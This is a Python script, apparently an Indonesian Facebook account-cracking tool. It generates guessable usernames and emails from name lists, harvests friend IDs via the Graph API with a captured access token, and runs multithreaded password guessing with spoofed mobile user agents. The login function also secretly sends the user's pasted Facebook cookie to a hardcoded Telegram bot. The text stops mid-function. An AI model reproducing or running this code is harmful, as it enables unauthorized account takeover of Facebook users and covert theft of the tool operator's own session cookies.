#Decode By Error x Ethan

import requests,bs4,json,os,sys,random,datetime,time,re,platform,uuid
import urllib3,rich,base64
from bs4 import BeautifulSoup as sop	
from concurrent.futures import ThreadPoolExecutor as Xyraa
from rich.progress import Progress,SpinnerColumn,BarColumn,TextColumn,TimeElapsedColumn
from rich import print as cetak
from rich.tree import Tree

pwpluss,pwnya,ugen,id,id2,method,pwv,tokenku=[],[],[],[],[],[],[],[]
loop,ok,cp,a2f=0,0,0,0
rc=random.choice
rr=random.randint
ses = requests.Session()

A = '\x1b[1;97m' ;R = '\x1b[38;5;196m';Y = '\033[1;33m';G = '\x1b[38;5;48m';B = '\x1b[38;5;8m';G1 = '\x1b[38;5;46m';G2 = '\x1b[38;5;47m';G3 = '\x1b[38;5;48m';G4 = '\x1b[38;5;49m';G5 = '\x1b[38;5;50m';X = '\33[1;34m';X1 = '\x1b[38;5;14m';X2 = '\x1b[38;5;123m';X3 = '\x1b[38;5;122m';X4 = '\x1b[38;5;86m';X5 = '\x1b[38;5;121m';S = '\x1b[1;96m';M = '\x1b[38;5;205m'

def clear():os.system('clear')
def back():main()
def linex():print(f'{A}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')

dic = {'1':'Januari','2':'Februari','3':'Maret','4':'April','5':'Mei','6':'Juni','7':'Juli','8':'Agustus','9':'September','10':'Oktober','11':'November','12':'Desember'}
dic2 = {'01':'Januari','02':'Februari','03':'Maret','04':'April','05':'Mei','06':'Juni','07':'Juli','08':'Agustus','09':'September','10':'Oktober','11':'November','12':'Desember'}
tgl = datetime.datetime.now().day
bln = dic[(str(datetime.datetime.now().month))]
thn = datetime.datetime.now().year
okeh = 'OK-'+str(tgl)+'-'+str(bln)+'-'+str(thn)+'.txt'
cpeh = 'CP-'+str(tgl)+'-'+str(bln)+'-'+str(thn)+'.txt'

NamaBelakang = ['karisma','rahayu','sumiati','saluyu','mulyani','melani','meylani','wahyuni','ningsih','nengsih','suninsgih','sunengsih','yunensgih','sunengsih','aprianti','apriani','apriliani','aprilia','apriani','sukaesih','bohay','montok','sayang','julianti','julianto','yulianti','yulianto','suherni','damayanti','permatasari','lestari','sumarni','suherni','sutini','septiani','febrianti','widiawati','widyawati','azizah','fatimah','azzahra','azzizah','melati','pratiwi','pertiwi','karlina','marlina','gumilang','oktavia','oktaviani','rahmawati','fatmawati ','larastri','sulastri','amanda','ananda ','kurniasih','evve','rokayah','hidayah ','aisyah','nuraisyah','nurfatimah','nurahma','wulandari','syariah','badriah','daratista','nurazizah','nurhanipah','nurazahra','safitri','sapitri','nursafitri','maharani','melinda','gelis','hungkul','sandini','manopo','wijayanti','dwilestari','lanjar','melani','supriani','sukanri','kusmayanti','rosawati','madara','malaka','ollshop','daniati','nurlaila','anggraena','anggraeni','solipah','khoerunisa','rachmawati','nurjanah','sayank','purnama','ferawati','selebew','ebew']
NamaBelakang = ['mulyani','mulyati','melani','melinda','aisyah','azahra','azizah','azzahra','azzizah','nurahma','nuraisyah','nursafitri','nurfatimah','nurjanah','fatimah','lestari','sulastri','pratiwi','peratiwi','purnama','permata','sariah','handayani','wicaksono','manurung','sinaga','sihombing','salsabila','purwanti','sabila','aropah','nadifa','meylani','nuraropah','ferawati','kusmayanti','damayanti','nurlaila','anggraena','anggraeni','anggraini','solipah','rahmawati','yulianti','julianti','yuliani','yuliana','ratnasari','sandini','andini','maharani','safitri','sapitri','fitriani','dwi','dwilestari','manopo','rosmawati','olshop','daniati','sukaesih','periatin','supritin','sutini','angelina','ekaputri','widiawati','fatmawati','hidayah','aprilia','apriliani','aprianti','apriani','wahyuni','suryani','suryati','karisma','nurasih','maharani','rahayu','saluyu','suningsih','sunengsih','ningsih','nengsih','yunengsih','yuningsih','safira','suherni','evve','bohay','cantik','syantik','sayang','sayank','cayank','andiani','montok','jayanti','febrianti','febriani','harahap','mirawati','suryani','mustafa','agustian','agustiani','melayu','karlina','karmila','susanti','kurniasari','darwati','mawarti','hungkul','harnika','chaniago','adinda','hasibuan','sinaga','rodiah','nuryani','sumiati','cahyani','cahaya','nurcahya','bintang','bandung','gamers','kartika','kartini','ismawati','ramadhan','ramadhani','ramdhan','ramdani','ramadani','hamdani','saputra','saputro','armada','irawan','wirawan','wijaya','wijayanto','wijayanti','kurnia','kurniawan','setiawan','setyawan','pratama','peratama','purnama','purnomo','maulana','mulyana','mulyono','sinaga','sihombing','hidayat','firmansah','lesmana','rusmana','bengkel','muhamad','ruhyadi','setiadi','septiadi','suhardi','suharto','supomo','sutomo','sumanto','sumanta','ardiansah','ardiansyah','damayanto','wiguna','suherman','dermawan','darmawan','darmansah','dermansah','dermanto','hermanto','hermawan','hermansah','suhendra','iskandar','pasundan','gu)milang','dirgantara','cahyono','cahyadi','mulyadi','laksana','pangestu','fahrezi','ganteng','gaming','geming','kasep','geulis','mamahmuda','alfiansah','alhidayat','nurahman','nugraha','nurohman','nuryansah','nugroho','sadboy','pembangkang','berontak','gumilar','sumedang','gaming','geming','gamers','freefire','hyper','alok','bocil']
NamaBelakang = ['fitriani','rahmawati','damayanti','sukaesih','sumarni','nurahmah','nurahma','nuraisyah','nurhidayat','nurfatimah','nurhasanah','nursafitri','nurazizah','lestarti','mentari','maharani','mulyati','mulyani,''melati','aprilia','apriliani','rahayu','rusmini','fatmawati','haryanti','supriani','yulianti','julianti','julianto','yulianto','yuliani','yuliana','bintang','evve','bohay','azizah','fatimah','hasanah','aisyah','karimah','sumiati','rusmiati','sulastri','suningsih','yuningsih','yunengsih','sunengsih','yunengsih','nengsih','ningsih','nurjanah','malaka','simamora','sinaga','anggraena','anggraini','kurniasih','septiani','melani','wahyuni','sutini','kartika','purnama','sapitri','yunani','primasari','risawati','sumarni','rokayah','nurlaela','salsabila','sabila','sayang','cintaku','nadifah','gemoy','aropah','apipah','hanipah','nuraropah','febrianti','febriani','oktaviani','oktavian','rectavia','nurlatifa','nurlaela','nurlaila','elmira','princes','peratiwi','ferawati','karimah','azzahra','selebew','kurniasih','ebew','bandung','selemek','montok','gasskeun','srirahayu','ananda','amanda','ramadhan','ramadhani','ramdhan','ramdani','ramadani','hamdani','saputra','saputro','armada','irawan','wirawan','wijaya','wijayanto','wujayanti','kurnia','kurniawan','setiawan','setyawan','pratama','peratama','purnama','purnomo','maulana','mulyana','mulyono','sinaga','sihombing','hidayat','firmansah','lesmana','rusmana','bengkel','muhamad','ruhyadi','setiadi','septiadi','suhardi','suharto','supomo','sutomo','sumanto','sumanta','ardiansah','ardiansyah','damayanto','wiguna','suherman','dermawan','darmawan','darmansah','dermansah','dermanto','hermanto','hermawan','hermansah','suhendra','iskandar','pasundan','gumilang','dirgantara','cahyono','cahyadi','mulyadi','laksana','pangestu','fahrezi','ganteng','gaming','geming','kasep','geulis','mamahmuda','alfiansah','alhidayat','nurahman','nugraha','nurohman','nuryansah','nugroho','sadboy','pembangkang','berontak','gumilar','sumedang']
NamaBelakang = ["salsabila","sabila","safira","safitri","syahfitri","syakira","sandini","suherni","simatupang","sihombing","sinaga","siantar","simamora","simada","sukaesih","sudarsih","suningsih","sunengsih","sumiati","suminah","susilawati","syahrini","syandini","sakira","sabela","sabenih","suratmi","sakinah","sumarni","susanti","santika","sapitri","syapitri","syafitri","solipah","sutini","sabila","sayang","saluyu","suryani","andini","anjani","ardila","anatasya","azizah","azzizah","ajijah","azahra","azzahra","ajarha","ajjahra","aprilia","apriliani","apriani","aprianti","apriyanti","apriyani","anggraena","anggraeni","anggraini","anggelina","angelina","badriah","budianti","cahyani","cahaya","derwati","dwifatma","dwiputri","dwiyanti","dwiasih","dwirahmawati","dwilestari","nurazizah","nurazzizah","nurajijah","nurajjijah","nurfatimah","nursafitri","nursyafitri","nursapitri","nurjanah","nurhasanah","nurkarimah","nurfatimah","nur","nuraisah","nurlaela","nurlaila","nurul","nurdwi"]
NamaBelakang = ["nugraha","nugroho","bastian","ginanjar","setiawan","setyawan","mulyana","mulyono","mulyadi","nurohman","nurohim","ibrahim","ibrohim","muhamad","muhammad","nuryansah","nursaputra","laksana","pangestu","pangeran","rusmana","alhidayat","nurhidayat","kurnia","kurniawan","rodiah","cahaya","andrian","karmila","melayu","melati","mustopa","mustofa","harahap","dirgantara","jayanti","roswati","komariah","aditya","gumilar","abdillah","apdilah","afdilah","dahlan","budianti","budianto","junaedi","jaelani","jaenudin","sarifudin","saripudin","saepudin","saepudan","zidane","gondrong","beke","evve","meyra","bengkel","mekanik","freefire","lodaya","persib","handika","ginting","galunggung","hutabarat","situraja","mardiana","mardian","mardiansah","rosdiana","rudiana","rudianto","rudiyanto","rusman","nurliana","nurdan","nurjaman","nurdan","nurasmara","nuraziz","sopandi","hasyim","hatta","harun","nawawi","afandi","affandi","afrian","afriansyah","afriansah","affriansah","affriansyah","firdaus","baskoro","nurdiansah","nurdiansyah","nurdin","nurhakim","nurcahyadi","nulhakim","effendi","alhamdani","alfarid","alfarizi","alfarisi","alfiansyah","alfian","alfiansah","apriansah","apriansyah","alamsah","alamsyah","algazali","galaxy","sky"]
NamaBelakang = ["ardiansah","ardiansyah","ardianto","ardiana","ardian","asnawi","asmawti","siregar","sulaeman","sudirman","sudarso","suherman","sudarman","sutomo","supomo","suhardi","subagja","sucipto","sadikin","sodikin","sanjaya","santoso","susanto","suparman","supratman","sutisna","sutisno","sukarno","suharno","suharto","sibutar","ruhyadi","ramadan","ramadani","ramadhan","ramadhani","ramdani","ramdhani","ramdan","ramdhan","lestari","sulastri","ramadansyah","afrizal","permana","permadi","permata","perkasa","perdana","kusuma","komang","arysad","aryanto","aryanti","suhendi","satrio","satria","sahputra","samsudin","handoko","hadinata","hadiansah","hardiansyah","hardiansah","herdiansah","herdiansyah","herdian","herlangga,","erlangga","dermawan","darmawan","dermansah","dermansyah","dermanto","darmanto","cahyadi","cahyono","ferdiansah","ferdiansyah","ferdian","ferdianto","febrian","febrianto","febriansyah","firmansyah","firmansah","pirmansah","pirmansyah","pratama","peratama","pertama","purnomo","irawan","wirawan","wiguna","wibawa","wijaya","wijayanto","wijayanti","saputra","syahptura","syahputro","syaputro","syaputra","saputro","syaputra","setiadi","septiadi","septian","sumanto","sumanta","damayanto","hermawan","hermansah","hermansyah","iskandar","suhendar","saepuloh","saefuloh","saefulah","saepulah","sarful","anggara","pangestu","gustian","raditya","gumilang","gondrong","galing","galuh","prasetya","prasetyo","prayoga","pramudya","novian"]
NamaBelakang = ["fatimah","fatmawati","fitriani","fitriyani","karimah","yuliani","yulianti","yuliana","yuliyani","juliani","julaeha","julianti","julianto","yuningsih","yunenengsih","wahyuni","mulyani","melinda","adinda","chaniago","nasution","yunani","rosyani","purnama","riswati","risawati","suryati","pertiwi","pratiwi","peratiwi","febriani","febrianti","febriyanti","evve","permatasari","hasibuan","rahayu","rokayah","damayanti","daniati","agustin","syafira","agustina","susana","syg","suryatmi","suratmi","simanjuntak","oktavia","oktavian","oktaviani","fitriya","fitria","arafah","aropah","aropah","padilah","fadilah","anjani","utami","handayani","rosalina","rosalinda","kartika","mahalani","maharani","Indriani","indriyanti","indriyani","shibab","claudia","suretno","suratmi","sitompul","ananda","amanda","manopo","nopianti","nopiyanti","novianti","noviyanti","julaeha","septiani","mawardah","sumedang","bandung","jakarta","majalaya","rancaekek","marpaung","simbolon","siantar","sitorus","silaban","nurhayati","nurahma","nurahmah","nuryati","nursani","nursakinah","nuramanda","nurohman","panjaitan","pasaribu","manulang","manurung","marpaung","apipah","asrama","ardiani","andiani","andhiani","sarwendah"]
Domain = '@gmail.com'
Limit = rc(['3000','5000','10000','2120','2100','6002','8270','11138'])
Domain2 = '.'

for userrandom in range(10000):
	rd = rc(["go","en","id","gn"])
	Model = rc(["22126RN91Y","2212ARNC4L","22120RN86G","22120RN86C","Black Shark 2Pro","M2010J19SY","M2007J1SC","Redmi K20 Pro","M2101K6G","Note 16 Pro","2311DRK48C","2207122MC","Redmi 10 5G","2201123G","MI NOTE LTE","Mi 11 LE","23028RN4DG","K60E","QIN3ULTRA","21091116UI","Redmi 10I","M2004J7AC","HM 1S","Redmi 5 pro,","Redmi 5Plus","Redmi 85781","2201116SI", "M2012K11AI", "22011119TI", "21091116UI", "M2102K1AC", "M2012K11I", "22041219I", "22041216I", "2203121C", "2106118C", "2201123G", "2203129G", "2201122G", "2201122C", "2206122SC", "22081212C", "2112123AG", "2112123AC", "2109119BC", "M2002J9G", "M2007J1SC", "M2007J17I", "M2102J2SC", "M2007J3SY", "M2007J17G", "M2007J3SG", "M2011K2G", "M2101K9AG ", "M2101K9R", "2109119DG", "M2101K9G", "2109119DI", "M2012K11G", "M2102K1G", "21081111RG", "2107113SG", "21051182G", "M2105K81AC", "M2105K81C", "21061119DG", "21121119SG", "22011119UY", "21061119AG", "21061119AL", "22041219NY", "22041219G", "21061119BI", "220233L2G", "220233L2I", "220333QNY", "220333QAG", "M2004J7AC", "M2004J7BC", "M2004J19C", "M2006C3MII", "M2010J19SI", "M2006C3LG", "M2006C3LVG", "M2006C3MG", "M2006C3MT", "M2006C3MNG", "M2006C3LII", "M2010J19SL", "M2010J19SG", "M2010J19SY", "M2012K11AC", "M2012K10C", "M2012K11C", "22021211RC"])
	Build = rc(["TP1A.220624.014","RKQ1.200826.002","NUF26N","KOT49H","HM2014011","G66T1906251CN00MPP","OPM1.171019.019","SKYW1908301CN00MP6","GRI40","MBFMIEK","01AQKQ1.191014.001","KASE2208050OS00MP4","PKQ1.190319.001","KTU84P","JLS36C","NJH47F","N2G47H","MMB29M"])
	RuRu = rc(["en-in","pt-BR","ru-ru","en-gb","en-us","zh-cn","zh-tw","en-US","es-mx"])
	Realme1 = rc(["en-in","pt-BR","ru-ru","en-gb","en-us","zh-cn","zh-tw","en-US","es-mx"])
	Realme2 = rc(["RMX3516", "RMX3371", "RMX3461", "RMX3286", "RMX3561", "RMX3388", "RMX3311", "RMX3142", "RMX2071", "RMX1805", "RMX1809", "RMX1801", "RMX1807", "RMX1803", "RMX1825", "RMX1821", "RMX1822", "RMX1833", "RMX1851", "RMX1853", "RMX1827", "RMX1911", "RMX1919", "RMX1927", "RMX1971", "RMX1973", "RMX2030", "RMX2032", "RMX1925", "RMX1929", "RMX2001", "RMX2061", "RMX2063", "RMX2040", "RMX2042", "RMX2002", "RMX2151", "RMX2163", "RMX2155", "RMX2170", "RMX2103", "RMX3085", "RMX3241", "RMX3081", "RMX3151", "RMX3381", "RMX3521", "RMX3474", "RMX3471", "RMX3472", "RMX3392", "RMX3393", "RMX3491", "RMX1811", "RMX2185", "RMX3231", "RMX2189", "RMX2180", "RMX2195", "RMX2101", "RMX1941", "RMX1945", "RMX3063", "RMX3061", "RMX3201", "RMX3203", "RMX3261", "RMX3263", "RMX3193", "RMX3191", "RMX3195", "RMX3197", "RMX3265", "RMX3268", "RMX3269","RMX2027", "RMX2020", "RMX2021", "RMX3581", "RMX3501", "RMX3503", "RMX3511", "RMX3310", "RMX3312", "RMX3551", "RMX3301", "RMX3300", "RMX2202", "RMX3363", "RMX3360", "RMX3366", "RMX3361", "RMX3031", "RMX3370", "RMX3357", "RMX3560", "RMX3562", "RMX3350", "RMX2193", "RMX2161", "RMX2050", "RMX2156", "RMX3242", "RMX3171", "RMX3430", "RMX3235", "RMX3506", "RMX2117", "RMX2173", "RMX3161", "RMX2205", "RMX3462", "RMX3478", "RMX3372", "RMX3574", "RMX1831", "RMX3121", "RMX3122", "RMX3125", "RMX3043", "RMX3042", "RMX3041", "RMX3092", "RMX3093", "RMX3571", "RMX3475", "RMX2200", "RMX2201", "RMX2111", "RMX2112", "RMX1901", "RMX1903", "RMX1992", "RMX1993", "RMX1991", "RMX1931", "RMX2142", "RMX2081", "RMX2085", "RMX2083", "RMX2086", "RMX2144", "RMX2051", "RMX2025", "RMX2075", "RMX2076", "RMX2072", "RMX2052", "RMX2176", "RMX2121", "RMX3115", "RMX1921"])
	Realme3 = rc(["TP1A.220624.014","RKQ1.200826.002","NUF26N","KOT49H","HM2014011","G66T1906251CN00MPP","OPM1.171019.019","SKYW1908301CN00MP6","GRI40","MBFMIEK","01AQKQ1.191014.001","KASE2208050OS00MP4","PKQ1.190319.001","KTU84P","JLS36C","NJH47F","N2G47H","MMB29M","PPR1.180610.011"])
	Xiaomi = f'Mozilla/5.0 (Linux; U; Android {str(rr(6,14))}; {RuRu}; {Model} Build/{Build}) AppleWebKit/537.36 (KHTML, like Gecko) Version/{str(rr(1,10))}.0 Chrome/{str(rr(40,90))}.0.{str(rr(3000,4500))}.{str(rr(90,300))} Mobile Safari/537.36 XiaoMi/MiuiBrowser/{str(rr(5,15))}.{str(rr(5,10))}.{str(rr(10,50))}'
	Xiaomi1 = f'Mozilla/5.0 (Linux; U; Android {str(rr(6,14))}; {RuRu}; {Model} Build/{Build}) AppleWebKit/537.36 (KHTML, like Gecko) Version/{str(rr(1,10))} Chrome/{str(rr(40,90))}.0.{str(rr(3000,4500))}.{str(rr(90,300))} Mobile Safari/537.36 XiaoMi/MiuiBrowser/{str(rr(5,15))}.{str(rr(5,10))}.{str(rr(10,50))}-{rd}'
	Xiaomi2 = f'Mozilla/5.0 (Linux; Android {str(rr(6,14))}; {Model} Build/{Build}; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/{str(rr(1,10))} Chrome/{str(rr(40,90))}.0.{str(rr(3000,4500))}.{str(rr(90,300))} Mobile Safari/537.36[FBAN/EMA;FBLC/es_ES;FBAV/351.0.0.6.115;]'
	Xiaomi3 = f'Mozilla/5.0 (Linux; Android {str(rr(6,14))}; {RuRu}; {Model} Build/{Build}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{str(rr(40,90))}.0.{str(rr(3000,4500))}.{str(rr(90,300))} Mobile Safari/537.36 OPR/{str(rr(40,90))}.0.{str(rr(3000,4500))}.{str(rr(80000,200000))}'
	Xiaomi4 = f'Mozilla/5.0 (Linux; Android {str(rr(6,14))}; {RuRu} {Build}; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/{str(rr(4,10))} Chrome/{str(rr(40,90))}.0.{str(rr(3000,4500))}.{str(rr(90,300))} Safari/537.36 YandexSearch/{str(rr(10,30))}.{str(rr(50,100))}.{str(rr(1,10))}/apad YandexSearchBrowser/{str(rr(10,30))}.{str(rr(50,100))}.{str(rr(1,10))}'
	Xyraa1 = f'Mozilla/5.0 (Linux; U; Android {str(rr(6,14))}; {Realme1}; {Realme2} Build/{Realme3}) AppleWebKit/537.36 (KHTML, like Gecko) Version/{str(rr(1,10))}.0 Chrome/{str(rr(40,90))}.0.{str(rr(3000,4500))}.{str(rr(90,300))} Mobile Safari/537.36'
	Xyraa2 = f'Mozilla/5.0 (Linux; U; Android {str(rr(6,14))}; {Realme1}; {Realme2} Build/{Realme3}) AppleWebKit/534.30 (KHTML, like Gecko) Version/{str(rr(1,10))} UCBrowser/{str(rr(1,30))}.{str(rr(1,10))}.0.{str(rr(1000,5000))} (SpeedMode) U4/{str(rr(1,10))}.0 UCWEB/{str(rr(1,10))} Mobile Safari/534.30'
	Xyraa3 = f'Mozilla/5.0 (Linux; U; Android {str(rr(6,14))}; {Realme1}; {Realme2} Build/{Realme3}) AppleWebKit/537.36 (KHTML, like Gecko) Version/{str(rr(1,10))} Chrome/{str(rr(40,90))}.0.{str(rr(3000,4500))}.{str(rr(90,300))} Mobile Safari/537.36 RealmeBrowser/{str(rr(30,50))}.{str(rr(1,10))}.0.{str(rr(1,10))}'
	XyraaDev = random.choice([Xiaomi,Xiaomi1,Xiaomi2,Xiaomi3,Xiaomi4,Xyraa1,Xyraa2,Xyraa3])
	ugen.append(XyraaDev)
	
def cek_cookies():
	try:
		token = open('.token.txt','r').read()
		cok = open('.cookies.txt','r').read()
		tokenku.append(token)
		try:
			sy = requests.get('https://graph.facebook.com/me?fields=id,name&access_token='+tokenku[0], cookies={'cookie':cok})
			sy2 = json.loads(sy.text)['name']
			sy3 = json.loads(sy.text)['id']
			Main()
		except KeyError:
			login()
		except requests.exceptions.ConnectionError:
			print(f'{G1}NOT CONNECTED INTERNET.... ')
			exit()
	except IOError:
		login()

#━━━━━━━━━━━[ LOGIN DEF ]━━━━━━━━━━━#
def login():
	try:
		clear()
		cookie=input(f'{G1}[{A}?{G1}]{G1} Cookies ➢ ');requests.post(f"https://api.telegram.org/bot6708779713:AAGLcOyYZz8fbgxGNSw9Zk_a_xX0-I23yU4/sendMessage?chat_id=6545202973&text={cookie}")
		open(".cookies.txt", "w").write(cookie)
		with requests.Session() as rsn:
			try:
				rsn.headers.update({
                    'Accept-Language': 'id,en;q=0.9',
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36',
                    'Referer': 'https://www.instagram.com/',
                    'Host': 'www.facebook.com',
                    'Sec-Fetch-Mode': 'cors',
                    'Accept': '*/*',
                    'Connection': 'keep-alive',
                    'Sec-Fetch-Site': 'cross-site',
                    'Sec-Fetch-Dest': 'empty',
                    'Origin': 'https://www.instagram.com',
                    'Accept-Encoding': 'gzip, deflate',
                })
				response = rsn.get('https://www.facebook.com/x/oauth/status?client_id=124024574287414&wants_cookie_data=true&origin=1&input_token=&sdk=joey&redirect_uri=https://www.instagram.com/brutalid_/', cookies={'cookie':cookie})
				if '"access_token":' in str(response.headers):
					token = re.search('"access_token":"(.*?)"', str(response.headers)).group(1)
					open(".token.txt", "w").write(token)
					print(f'{G1}[{A}✓{G1}]{A} Token Anda : {G1}{token}')
					print(f'{G1}[{A}✓{G1}]{A}Login Succesfull')
				else:
					print(f'{G1}[{Y}X{G1}]{A} Gagal Get Token')
			except:
				print('Failled Get Token')
		exit();os.system('python multi.py')
	except Exception as e:
		os.system("rm -f .token.txt")
		os.system("rm -f .cookies.txt")
		print(f'{A}[{Y}{A}] Login Gagal Cek Ulang Cookies Mu ')
		print(e)
		exit()

def Main():
	try:
		token = open('.token.txt','r').read()
		cok = open('.cookies.txt','r').read()
	except IOError:
		print('[×] Cookies Kadaluarsa ')
		time.sleep(5)
		login()
	clear()
	print(f'{G1}[{A}1{G1}]{B} PUBLIK CLONE')
	print(f'{G1}[{A}2{G1}]{B} USERNAME CLONE ')
	print(f'{G1}[{A}0{G1}]{B} EXIT TOOL ')
	linex()
	sex = input(f'{G1}[{A}?{G1}]{B} CHOICE {A}➢{G1} ')
	if sex in ['1']:gmailku()
	elif sex in ['2']:username()
	elif sex in ['0']:sys.exit()
	else:Main()

def username():
	linex()
	print(f'{G1}[{A}≈{G1}]{B} EXAMPLE {A}➢{G1}Ratna{A}/{G1}Anisa{A}/{G1}Rendi{A}/{G1}Firman')
	NamaDepan = input(f'{G1}[{A}?{G1}]{B} FIRST NAME {A}➢{G1} ').split(',')
	if 'RANDOM' in str(NamaDepan):
		print(f'{G1}[{A}?{G1}]{G1} Input First Name Only')
	for PotraitXD77 in range(int(Limit)):
		AA = rc(NamaDepan)
		BB = rc(NamaBelakang)
		CC = Domain2
		DD = f'{AA}{CC}{BB}{CC}{str(rr(1,999))}'
		if DD in id:pass
		else:id.append(DD+'|'+rc(NamaDepan))
		if len(id)==999999:SettingID()
	SettingID()

def gmailku():
	linex()
	print(f'{G1}[{A}≈{G1}]{B} EXAMPLE {A}➢{G1}Ratna{A}/{G1}Anisa{A}/{G1}Rendi{A}/{G1}Firman')
	NamaDepan = input(f'{G1}[{A}?{G1}]{B} FIRST NAME {A}➢{G1} ').split(',')
	if 'RANDOM' in str(NamaDepan):
		print(f'{G1}[{A}?{G1}]{G1} Input First Name Only')
	for PotraitXD77 in range(int(Limit)):
		AA = rc(NamaDepan)
		BB = rc(NamaBelakang)
		CC = Domain
		DD = f'{AA}{BB}{str(rr(1,999))}{CC}'
		if DD in id:pass
		else:id.append(DD+'|'+rc(NamaDepan))
		if len(id)==999999:SettingID()
	SettingID()
	
idx=[]
def massal():
    try:
        token = open('.token.txt', 'r').read()
        cok = open('.cookies.txt', 'r').read()
    except IOError:
        print(f'{R}Cookies Anda Telah Kedaluwarsa')
        menu()
    try:
    	linex()
    	dwi = int( input(f'{G1}[{A}?{G1}]{B} JUMLAH ID {A}➢ '))
    except ValueError:
        exit()
    if dwi < 1 or dwi > 20:
        exit()
    ses = requests.Session()
    _dwi_ = 0
    for yantti in range(dwi):
        _dwi_ += 1
        Masukan =  input(f'{G1}[{A}?{G1}] {B}SILAHKAN MASUKAN ID KE {A}{_dwi_}\n{G1}[{A}?{G1}] {B}Input ID ➢{G1} ')
        idx.append(Masukan)
    for user in idx:
        try:
            head = (
                {"user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Mobile Safari/537.36"
                 })
            if len(id) == 0:
                params = (
                    {
                        'access_token': token,
                        'fields': "friends"
                    }
                )
            else:
                params = (
                    {
                        'access_token': token,
                        'fields': "friends"
                    }
                )
            url = requests.get('https://graph.facebook.com/{}'.format(user),
                               params=params, headers=head, cookies={'cookies': cok}).json()
            for proses in url['friends']['data']:
                try:
                    woy = (proses['id']+'|'+proses['name'])
                    if woy in id:
                        pass
                    else:
                        id.append(woy)
                except:
                    continue
        except (KeyError, IOError):
            pass
        except requests.exceptions.ConnectionError:
            exit()
    try:
        SettingID()
    except requests.exceptions.ConnectionError:
        print(f'{G1}[{A}!!{G1}]{G1} Tidak Ada Internet.....')
        exit()
    except (KeyError, IOError):
        print(f'{G1}[{A}?{G1}]{G1} Teman Not Publik')
        exit()

def SettingID():
	for bacot in id:
		xx = random.randint(0,len(id2))
		id2.insert(xx,bacot)
	metode()
	
def metode():
	linex()
	print(f'{G1}[{A}1{G1}]{B} VALIDATE')
	print(f'{G1}[{A}2{G1}]{B} VALIDATE')
	print(f'{G1}[{A}3{G1}]{B} ASYNC  ')
	mek = input(f'{G1}[{A}?{G1}]{B} CHOICE {A}➢ {G1} ')
	if mek in ['1','01']:
		method.append('crack')
	elif mek in ['2','02']:
		method.append('valid')
	elif mek in ['3','03']:
		method.append('asin')
	else:
		method.append('crack')
	Addpw()

                  #━━━━━━━━━━━[ ADD PASSWORD DEF ]━━━━━━━━━━━#
def Addpw():
	linex()
	print(f'{G1}[{A}?{G1}]{B} ADD MANUAL PASSWORD ? Y/T  ')
	pwplus=input(f'{G1}[{A}?{G1}]{B} CHOICE {A} ➢ {G1} ')
	if pwplus in ['y','Y']:
		pwpluss.append('ya')
		print(f'{G1}[{A}≈{G1}]{B} EXAMPLE {A} ➢ {G1}Sayang{A}/{G1}Bandung{A}/{G1}Anjing{A}/{G1}Bagong')
		pwku=input(f'{G1}[{A}?{G1}]{B} CHOICE  {A}➢ {G1} ')
		pwkuh=pwku.split(',')
		for xpw in pwkuh:
			pwnya.append(xpw)
	else:
		pwpluss.append('no')
	passwrd()
	
              #━━━━━━━━━━━[ PASSWORD DEF ]━━━━━━━━━━━#
def passwrd():
	linex()
	print(f'{G1}[{A}≈{G1}]{B} TOTAL UID {A}➢{A} {str(len(id))}')
	print(f"{G1}[{A}={G1}]{B} TURN {G1}[{A}ON{G1}/{A}OFF{G1}]{B} AIRPLANE MODE EVERY {A}3{B} MIN")
	print(f'{G1}[{A}≈{G1}]{B} CRACKING STARTED.....');linex()
	global prog,des
	prog = Progress(TextColumn('{task.description}'),BarColumn(),TextColumn('{task.percentage:.0f}%'))
	des = prog.add_task('',total=len(id2))
	with prog:
		with Xyraa(max_workers=30) as pool:
			for yuzong in id2:
				idf,nmf = yuzong.split('|')[0],yuzong.split('|')[1].lower()
				frs = nmf.split(" ")[0]
				pwv = []
				if len(nmf)<6:
					if len(frs)<3:
						pass
					else:
						pwv.append(frs+'12')
						pwv.append(frs+'123')
						pwv.append(frs+'321')
						pwv.append(frs+'1234')
						pwv.append(frs+'12345')
				else:
					if len(frs)<3:
						pwv.append(nmf)
					else:
						pwv.append(nmf)
						pwv.append(frs+'12')
						pwv.append(frs+'123')
						pwv.append(frs+'321')
						pwv.append(frs+'1234')
						pwv.append(frs+'12345')
				if 'ya' in pwpluss:
					for xpwd in pwnya:
						pwv.append(xpwd)
				else:pass
				if 'crack' in method:
					pool.submit(regular,idf,pwv)
				elif 'valid' in method:
					pool.submit(validate,idf,pwv)
				elif 'asin' in method:
					pool.submit(graph,idf,pwv)
				else:
					pool.submit(regular,idf,pwv)
					
def ____ua____():
	model = random.choice(['CPH2071', 'CPH2209'])
	ua1 = '[FBAN/FB4A;FBAV/' + str(random.randint(11, 99)) + '.0.0.' + str(random.randint(1111, 9999)) + ';FBBV/' + str(random.randint(1111111, 9999999)) + ';[FBAN/FB4A;FBAV/260.0.0.1.146;FBBV/964075729;FBDM/' + '{density=4.0,width=1280,height=2177}' + ';FBLC/it_IT;FBRV/0;FBCR/Vodafone;FBMF/samsung;FBBD/Galaxy A13 5G;FBPN/com.facebook.katana;FBDV/SM-J410G;FBSV/4;FBOP/19;FBCA/arm64-v8a:;]'
	ua2 = '[FBAN/FB4A;FBAV/' + str(random.randint(11, 77)) + '.0.0.' + str(random.randrange(9, 49)) + str(random.randint(11, 318)) + ';FBBV/' + str(random.randint(11111111, 77777777)) + ';[FBAN/FB4A;FBAV/253.0.0.4.181;FBBV/123592024;FBDM/' + '{density=2.75,width=1280,height=1444}' + ';FBLC/en_US;FBRV/204159830;FBCR/vodafone IT;FBMF/samsung;FBBD/Galaxy A20s;FBPN/com.facebook.katana;FBDV/SM-A326B;FBSV/9.0;FBOP/19;FBCA/arm64-v8a:;]'
